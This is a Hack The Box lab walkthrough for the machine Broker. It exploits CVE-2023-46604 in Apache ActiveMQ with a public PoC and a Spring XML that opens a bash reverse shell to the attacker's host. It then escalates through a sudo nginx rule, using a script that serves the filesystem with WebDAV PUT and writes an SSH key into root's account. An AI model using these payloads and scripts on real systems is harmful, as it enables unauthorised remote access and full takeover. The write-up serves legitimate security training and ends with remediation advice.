---
title: "Broker 📩"
date: 2026-12-13
summary: "An easy-difficulty Linux lab chaining CVE-2023-46604, an unauthenticated deserialization flaw in Apache ActiveMQ's OpenWire transport, for a shell as activemq, and a sudo rule for nginx that lets us start it as root with our own config and write an SSH key into root's account."
platforms: ["Hack The Box"]
tags: ["Linux"]
difficulty: "Easy"
cover:
  image: "images/machine-card.png"
  alt: "Broker machine card"
  hidden: true
---

In this walkthrough, we will be compromising Broker, an easy-difficulty Linux machine from Hack The Box. The engagement starts with VPN access to a single host and no credentials. Apart from SSH, most of what the host exposes belongs to Apache ActiveMQ 5.15.15, a message broker. That version is vulnerable to CVE-2023-46604, an unauthenticated deserialization flaw in its OpenWire transport, and we use it to have the broker load a Spring configuration from our host that starts a reverse shell as `activemq`. `sudo -l` shows `activemq` can run nginx as root with any arguments. Through a root nginx serving the whole filesystem with WebDAV `PUT` enabled, we write our SSH key into root's `authorized_keys`, and the key logs us in as root.

![Broker machine card](images/machine-card.png)

Created by: [TheCyberGeek](https://app.hackthebox.com/machines/Broker)

Let's get started.

## Scope

**Target:** `10.129.230.87`

## RustScan

We start with RustScan to find the open ports quickly. It hands them straight to Nmap, which identifies service versions with `-sV` and runs the default script set with `-sC` to pull banners, certificates, and other details.

```
rustscan -a 10.129.230.87 -- -sC -sV
```

```
PORT      STATE SERVICE    REASON         VERSION
22/tcp    open  ssh        syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJ+m7rYl1vRtnm789pH3IRhxI4CNCANVj+N5kovboNzcw9vHsBwvPX3KYA3cxGbKiA0VqbKRpOHnpsMuHEXEVJc=
|   256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOtuEdoYxTohG80Bo6YCqSzUY9+qbnAFnhsk4yAZNqhM
80/tcp    open  http       syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  basic realm=ActiveMQRealm
|_http-title: Error 401 Unauthorized
|_http-server-header: nginx/1.18.0 (Ubuntu)
1883/tcp  open  mqtt       syn-ack ttl 63
| mqtt-subscribe:
|   Topics and their most recent payloads:
|     ActiveMQ/Advisory/MasterBroker:
|_    ActiveMQ/Advisory/Consumer/Topic/#:
5672/tcp  open  amqp?      syn-ack ttl 63
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, GetRequest, HTTPOptions, RPCCheck, RTSPRequest, SSLSessionReq, TerminalServerCookie:
|     AMQP
|     AMQP
|     amqp:decode-error
|_    7Connection from client using unsupported AMQP attempted
|_amqp-info: ERROR: AQMP:handshake expected header (1) frame, but was 65
8161/tcp  open  http       syn-ack ttl 63 Jetty 9.4.39.v20210325
|_http-server-header: Jetty(9.4.39.v20210325)
|_http-title: Error 401 Unauthorized
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  basic realm=ActiveMQRealm
38653/tcp open  tcpwrapped syn-ack ttl 63
61613/tcp open  stomp      syn-ack ttl 63 Apache ActiveMQ
| fingerprint-strings:
|   HELP4STOMP:
|     ERROR
|     content-type:text/plain
|     message:Unknown STOMP action: HELP
|     org.apache.activemq.transport.stomp.ProtocolException: Unknown STOMP action: HELP
|     org.apache.activemq.transport.stomp.ProtocolConverter.onStompCommand(ProtocolConverter.java:258)
|     org.apache.activemq.transport.stomp.StompTransportFilter.onCommand(StompTransportFilter.java:85)
|     org.apache.activemq.transport.TransportSupport.doConsume(TransportSupport.java:83)
|     org.apache.activemq.transport.tcp.TcpTransport.doRun(TcpTransport.java:233)
|     org.apache.activemq.transport.tcp.TcpTransport.run(TcpTransport.java:215)
|_    java.lang.Thread.run(Thread.java:750)
61614/tcp open  http       syn-ack ttl 63 Jetty 9.4.39.v20210325
|_http-server-header: Jetty(9.4.39.v20210325)
|_http-title: Site doesn't have a title.
|_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
| http-methods:
|   Supported Methods: GET HEAD TRACE OPTIONS
|_  Potentially risky methods: TRACE
61616/tcp open  apachemq   syn-ack ttl 63 ActiveMQ OpenWire transport 5.15.15
```

SSH is on 22, and most of the rest is Apache ActiveMQ. nginx on 80 and Jetty on 8161 both ask for basic auth in `ActiveMQRealm`, MQTT on 1883 lists ActiveMQ advisory topics, and STOMP on 61613 and OpenWire on 61616 identify as ActiveMQ. OpenWire reports version 5.15.15. Before turning to the web server, we check whether SSH accepts password authentication.

```
ssh root@10.129.230.87
```

```
The authenticity of host '10.129.230.87 (10.129.230.87)' can't be established.
ED25519 key fingerprint is: SHA256:TgNhCKF6jUX7MG8TC01/MUj/+u0EBasUVsdSQMHdyfY
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:18: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.230.87' (ED25519) to the list of known hosts.
root@10.129.230.87's password: 
```

![SSH password prompt](images/ssh-password-auth.png)

*SSH prompting for a password, confirming password authentication is enabled*

SSH prompts for a password, so password authentication is on. With nothing to try against it, we move to the web server.

## HTTP (Port 80)

We browse to port 80, which asks for a login.

```
http://10.129.230.87/
```

We try ActiveMQ's default console login, `admin:admin`. It works and lands on a welcome page, where the Manage ActiveMQ broker link opens `/admin/` and shows version 5.15.15, the same one OpenWire reports.

![ActiveMQ web console](images/activemq-console.png)

*The ActiveMQ broker page at /admin/ after the admin:admin login, reporting version 5.15.15*

Searching that version turns up CVE-2023-46604.

## Shell as activemq (user.txt)

CVE-2023-46604 is an unauthenticated deserialization flaw in ActiveMQ's OpenWire transport, fixed for this release line in 5.15.16. When the broker reads an exception response off the wire, it builds whatever class the packet names, with the packet's message as the only argument, and never checks that the class is an exception. Exploits name Spring's `ClassPathXmlApplicationContext`, which is on ActiveMQ's classpath and loads a Spring configuration from the URL it is given, creating the objects the file defines. [rootsecdev's PoC](https://github.com/rootsecdev/CVE-2023-46604) sends that packet, so we clone it.

```
git clone https://github.com/rootsecdev/CVE-2023-46604.git
```

```
Cloning into 'CVE-2023-46604'...
remote: Enumerating objects: 28, done.
remote: Counting objects: 100% (28/28), done.
remote: Compressing objects: 100% (23/23), done.
remote: Total 28 (delta 12), reused 8 (delta 3), pack-reused 0 (from 0)
Receiving objects: 100% (28/28), 1.64 MiB | 1.99 MiB/s, done.
Resolving deltas: 100% (12/12), done.
```

We move into the clone, where `poc-linux.xml` defines a `ProcessBuilder` that starts a bash reverse shell as the file loads, and set our IP and port in it.

```
cd CVE-2023-46604
```

```
cat poc-linux.xml
```

```
<?xml version="1.0" encoding="UTF-8" ?>
<beans xmlns="http://www.springframework.org/schema/beans"
   xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
   xsi:schemaLocation="
 http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
        <constructor-arg>
        <list>
            <value>bash</value>
            <value>-c</value>
            <!-- This command will give a reverse shell on port 9001. HTML Entity Encoded. Change IP as needed -->
            <value>bash -i &#x3E;&#x26; /dev/tcp/10.10.15.34/1337 0&#x3E;&#x26;1</value>
        </list>
        </constructor-arg>
    </bean>
</beans>
```

Update the IP and port to your own.

We serve the file from our host so the broker can fetch it.

```
python3 -m http.server 8000
```

We start Penelope, a reverse shell handler that upgrades the session to a full TTY on its own, and leave it listening on our port.

```
penelope -p 1337
```

We run the PoC against OpenWire on 61616, pointing it at the file.

```
go run main.go -i 10.129.230.87 -p 61616 -u http://10.10.15.34:8000/poc-linux.xml
```

```
     _        _   _           __  __  ___        ____   ____ _____ 
    / \   ___| |_(_)_   _____|  \/  |/ _ \      |  _ \ / ___| ____|
   / _ \ / __| __| \ \ / / _ \ |\/| | | | |_____| |_) | |   |  _|  
  / ___ \ (__| |_| |\ V /  __/ |  | | |_| |_____|  _ <| |___| |___ 
 /_/   \_\___|\__|_| \_/ \___|_|  |_|\__\_\     |_| \_\\____|_____|

[*] Target: 10.129.230.87:61616
[*] XML URL: http://10.10.15.34:8000/poc-linux.xml

[*] Sending packet: 000000781f000000000000000000010100426f72672e737072696e676672616d65776f726b2e636f6e746578742e737570706f72742e436c61737350617468586d6c4170706c69636174696f6e436f6e74657874010025687474703a2f2f31302e31302e31352e33343a383030302f706f632d6c696e75782e786d6c
```

![PoC sending the packet](images/exploit-run.png)

*rootsecdev's PoC sending the exception response that points the broker at poc-linux.xml*

The hex is the exception response itself, carrying the Spring class name and our XML URL. Penelope catches a shell as `activemq`. The user flag is in `/home/activemq`.

![Shell as activemq and user.txt](images/user-flag.png)

*A Penelope shell as activemq with user.txt listed in /home/activemq*

## Shell as root (root.txt)

We check what `activemq` is allowed to run under sudo.

```
sudo -l
```

```
Matching Defaults entries for activemq on broker:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User activemq may run the following commands on broker:
    (ALL : ALL) NOPASSWD: /usr/sbin/nginx
```

![sudo privileges for activemq](images/sudo-privileges.png)

*sudo -l showing activemq can run /usr/sbin/nginx as root without a password*

`activemq` can run `/usr/sbin/nginx` as root with no password. The rule names no arguments, so sudo allows any.

nginx loads whatever configuration `-c` names. A `user root;` line in that config keeps the worker processes, the ones that serve requests, running as root instead of an unprivileged account. [DylanGrl's script](https://gist.github.com/DylanGrl/ab497e2f01c7d672a80ab9561a903406) writes such a config, serving `/` on port 1339 with WebDAV `PUT` enabled, so one HTTP request can create or overwrite a file in any existing directory on the host. It then generates an SSH key pair, prints the private key, and `PUT`s the public key into `/root/.ssh/authorized_keys`. We copy the script into `poc2.sh` on Kali.

```
cat poc2.sh
```

```
echo "[+] Creating configuration..."
cat << EOF > /tmp/nginx_pwn.conf
user root;
worker_processes 4;
pid /tmp/nginx.pid;
events {
        worker_connections 768;
}
http {
	server {
	        listen 1339;
	        root /;
	        autoindex on;
	        dav_methods PUT;
	}
}
EOF
echo "[+] Loading configuration..."
sudo nginx -c /tmp/nginx_pwn.conf
echo "[+] Generating SSH Key..."
ssh-keygen
echo "[+] Display SSH Private Key for copy..."
cat .ssh/id_rsa
echo "[+] Add key to root user..."
curl -X PUT localhost:1339/root/.ssh/authorized_keys -d "$(cat .ssh/id_rsa.pub)"
echo "[+] Use the SSH key to get access"
```

We serve it the same way.

```
python3 -m http.server 8000
```

ssh-keygen saves the key pair in the home folder, but the script reads it back from `.ssh` relative to where it runs, so in the `activemq` shell we move to `/home/activemq` before downloading it.

```
cd /home/activemq
```

```
wget http://10.10.15.34:8000/poc2.sh
```

```
--2026-12-14 04:36:21--  http://10.10.15.34:8000/poc2.sh
Connecting to 10.10.15.34:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 612 [application/x-sh]
Saving to: ‘poc2.sh’

poc2.sh                                                         100%[====================================================================================================================================================>]     612  --.-KB/s    in 0.001s  

2026-12-14 04:36:21 (712 KB/s) - ‘poc2.sh’ saved [612/612]
```

We make it executable and run it.

```
chmod +x poc2.sh
```

```
./poc2.sh
```

```
[+] Creating configuration...
[+] Loading configuration...
nginx: [emerg] bind() to 0.0.0.0:1339 failed (98: Unknown error)
nginx: [emerg] bind() to 0.0.0.0:1339 failed (98: Unknown error)
nginx: [emerg] bind() to 0.0.0.0:1339 failed (98: Unknown error)
nginx: [emerg] bind() to 0.0.0.0:1339 failed (98: Unknown error)
nginx: [emerg] bind() to 0.0.0.0:1339 failed (98: Unknown error)
nginx: [emerg] still could not bind()
[+] Generating SSH Key...
Generating public/private rsa key pair.
Enter file in which to save the key (/home/activemq/.ssh/id_rsa): 
Created directory '/home/activemq/.ssh'.
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in /home/activemq/.ssh/id_rsa
Your public key has been saved in /home/activemq/.ssh/id_rsa.pub
The key fingerprint is:
SHA256:b3SaEDTVm6TadCLYWdZbw8jVtaydcGG19peQRLu90aA activemq@broker
The key's randomart image is:
+---[RSA 3072]----+
|        o..+.*.+=|
|       . .o B O =|
|       o.+ o X.B |
|      . +.+ =.X.=|
|        S=.oEo *+|
|        .+.+    +|
|          =    . |
|         .       |
|                 |
+----[SHA256]-----+
[+] Display SSH Private Key for copy...
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----
[+] Add key to root user...
[+] Use the SSH key to get access
```

![poc2.sh run](images/poc2-run.png)

*poc2.sh loading its nginx config, generating an SSH key pair, and printing the private key*

ssh-keygen asks where to save the key and for a passphrase, and we press Enter at each, taking the default path and no passphrase.

nginx reports that it cannot bind 1339, but the script carries on, and we come back to why once we are root.

We copy the private key into `id_rsa` on Kali. SSH refuses to use a private key that other users can read, so we restrict it to our own account with `chmod 600`.

```
chmod 600 id_rsa
```

We log in as root with the key.

```
ssh -i id_rsa root@10.129.230.87
```

```
Welcome to Ubuntu 22.04.3 LTS (GNU/Linux 5.15.0-88-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Mon Dec 14 04:39:00 AM UTC 2026

  System load:           0.046875
  Usage of /:            70.7% of 4.63GB
  Memory usage:          12%
  Swap usage:            0%
  Processes:             161
  Users logged in:       0
  IPv4 address for eth0: 10.129.230.87
  IPv6 address for eth0: dead:beef::a0de:adff:fea6:46bc

 * Strictly confined Kubernetes makes edge and IoT secure. Learn how MicroK8s
   just raised the bar for easy, resilient and secure K8s cluster deployment.

   https://ubuntu.com/engage/secure-kubernetes-at-the-edge

Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

root@broker:~# whoami
root
root@broker:~# ls /root
cleanup.sh  root.txt
```

We are root, and the final flag is in `/root`.

![Root shell and root.txt](images/root-flag.png)

*An SSH session as root with root.txt listed in /root*

As root, we can see what holds 1339. `ss` names the process, and `ps` shows its command line.

```
ss -tlnp | grep 1339
```

```
LISTEN 0      511          0.0.0.0:1339       0.0.0.0:*    users:(("nginx",pid=1359,fd=6),("nginx",pid=1358,fd=6),("nginx",pid=1357,fd=6),("nginx",pid=1356,fd=6),("nginx",pid=1355,fd=6))
```

```
ps -ef | grep nginx
```

```
root         930       1  0 03:51 ?        00:00:00 nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
www-data     931     930  0 03:51 ?        00:00:00 nginx: worker process
www-data     932     930  0 03:51 ?        00:00:00 nginx: worker process
root        1355       1  0 04:36 ?        00:00:00 nginx: master process nginx -c /tmp/nginx_pwn.conf
root        1356    1355  0 04:36 ?        00:00:00 nginx: worker process
root        1357    1355  0 04:36 ?        00:00:00 nginx: worker process
root        1358    1355  0 04:36 ?        00:00:00 nginx: worker process
root        1359    1355  0 04:36 ?        00:00:00 nginx: worker process
root        1531    1466  0 04:48 pts/1    00:00:00 grep --color=auto nginx
```

![nginx on 1339](images/nginx-1339.png)

*ss and ps in the root session showing a root nginx running /tmp/nginx_pwn.conf on 1339, its workers also root*

An nginx master running as root with `-c /tmp/nginx_pwn.conf`, the file the script writes, already holds 1339 when our run starts nginx, which is why that bind fails. Its four workers run as root, matching the script's `worker_processes 4;` and `user root;`, while the other master, `/usr/sbin/nginx` from 03:51, runs its workers as `www-data`. The script's `PUT` reaches this nginx instead, and the root login above shows it landed.

## Final Thoughts

The foothold came straight from the version. Once the console showed 5.15.15, I searched it and found CVE-2023-46604 and a working PoC. The nginx sudo rule took a second search, which turned up a short script that handles the whole escalation.

ActiveMQ needs patching like any exposed service, and since the flaw needs no login, OpenWire on 61616 should answer only the hosts that use it. A sudo rule that names nginx with no arguments is root for whoever holds it, because nginx will load any config it is given, including one that keeps its workers running as root. The rule has to spell out the exact arguments the job needs, such as `-s reload`.

— 0xB1rd
